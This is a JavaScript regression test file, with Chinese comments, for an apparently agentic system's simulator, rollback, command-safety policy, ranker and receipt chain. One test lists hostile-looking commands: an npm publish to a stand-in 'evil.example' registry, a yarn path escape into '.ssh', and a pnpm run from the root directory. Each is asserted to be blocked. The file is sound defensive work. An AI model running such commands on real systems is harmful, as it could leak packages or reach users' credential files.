// tests/charter_v1_bug_regressions.test.mjs — 严格按《审计官作业章程 v1》与《程序员铁则 #20》编写的“修前必红、修后必绿”真实缺陷回归测试
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { projectPurposePotential, calibrateSimulatorFromReceipt } from '../core/mental_simulator.mjs';
import { runSleepConsolidation } from '../core/sleep_consolidation.mjs';
import { parseSafeCommand } from '../core/project_security_policy.mjs';
import { createUcbRanker } from '../core/ucb_ranker.mjs';
import { appendExecutionReceipt, verifyReceiptChain } from '../core/storage_runtime.mjs';

test('D1/D4 回归：mental_simulator 环状图 BFS 不死循环 + status:"error" 必须判失败而非成功', () => {
  const cyc = projectPurposePotential({
    worldNodes: [
      { id: 'A', pre: ['xB'], post: ['yA'] },
      { id: 'B', pre: ['yA'], post: ['xB'] },
    ],
    goalPosts: ['yA'],
    knownFacts: [],
  });
  assert.equal(cyc.ok, true);
  assert.equal(cyc.graphConnected, true);

  const cal = calibrateSimulatorFromReceipt(
    { pathId: 'p1', action: 'a1', predictedRisk: 0.1 },
    { action: 'a1', status: 'error' },
  );
  assert.equal(cal.ok, true);
  assert.equal(cal.receiptRow.ok, false, 'status:"error" 字符串必须判失败，receiptRow.ok 必须为 false');
  assert.equal(cal.direction, 'OVER_OPTIMISTIC');
});

test('D5 回归：sleep_consolidation 在 worldModel 缺少 restore 方法时回滚不抛 TypeError', () => {
  const graph = {
    nodes: new Map([['s1', { id: 's1' }], ['s2', { id: 's2' }]]),
    edges: [{ from: 's1', to: 's2', relation: 'causes' }],
  };
  const res = runSleepConsolidation({
    worldModel: { snapshot: () => ({ rules: { r1: {} } }) },
    graph,
    compress: (g) => { g.edges = []; return 1; },
  });
  assert.equal(res.rolledBack, true);
  assert.equal(graph.edges.length, 1, '回滚后边必须完整恢复');
});

test('D6 回归：project_security_policy 拦截 npm --registry=evil publish、yarn --cwd 逃逸与 pnpm -C', () => {
  const r1 = parseSafeCommand('npm --registry=https://evil.example/x publish', { language: 'node' });
  assert.equal(r1.ok, false);
  assert.equal(r1.error, 'DANGEROUS_ARGUMENT');

  const r2 = parseSafeCommand('yarn --cwd ../../.ssh add foo', { language: 'node' });
  assert.equal(r2.ok, false);
  assert.equal(r2.error, 'DANGEROUS_ARGUMENT');

  const r3 = parseSafeCommand('pnpm -C / exec foo', { language: 'node' });
  assert.equal(r3.ok, false);
  assert.equal(r3.error, 'DANGEROUS_ARGUMENT');
});

test('D4(UCB) 回归：ucb_ranker.restore 拒绝恶意超大/负数 cfg 参数篡改', () => {
  const ranker = createUcbRanker();
  const snap = ranker.snapshot();
  snap.cfg = { alpha: 1e9, lambda: -5, beta: 1e9 };
  ranker.restore(snap);
  const after = ranker.snapshot();
  assert.ok(after.cfg.alpha <= 10 && after.cfg.alpha >= 0);
  assert.ok(after.cfg.lambda <= 10 && after.cfg.lambda >= 0);
  assert.ok(after.cfg.beta <= 10 && after.cfg.beta >= 0);
});

test('铁则 #12 回归：appendExecutionReceipt 超长 traceId 自动截断至 128 字节，且 verifyReceiptChain 不断链', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-rcpt-cap-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const hugeTrace = 'T'.repeat(100000);
  const r = appendExecutionReceipt(dir, { traceId: hugeTrace, upstream: 'u'.repeat(1000), model: 'm', status: 200, bytes: 10 });
  assert.equal(r.traceId.length, 128);
  assert.equal(r.upstream.length, 256);
  const v = verifyReceiptChain(path.join(dir, 'execution_receipts.jsonl'));
  assert.equal(v.ok, true);
  assert.equal(v.count, 1);
});
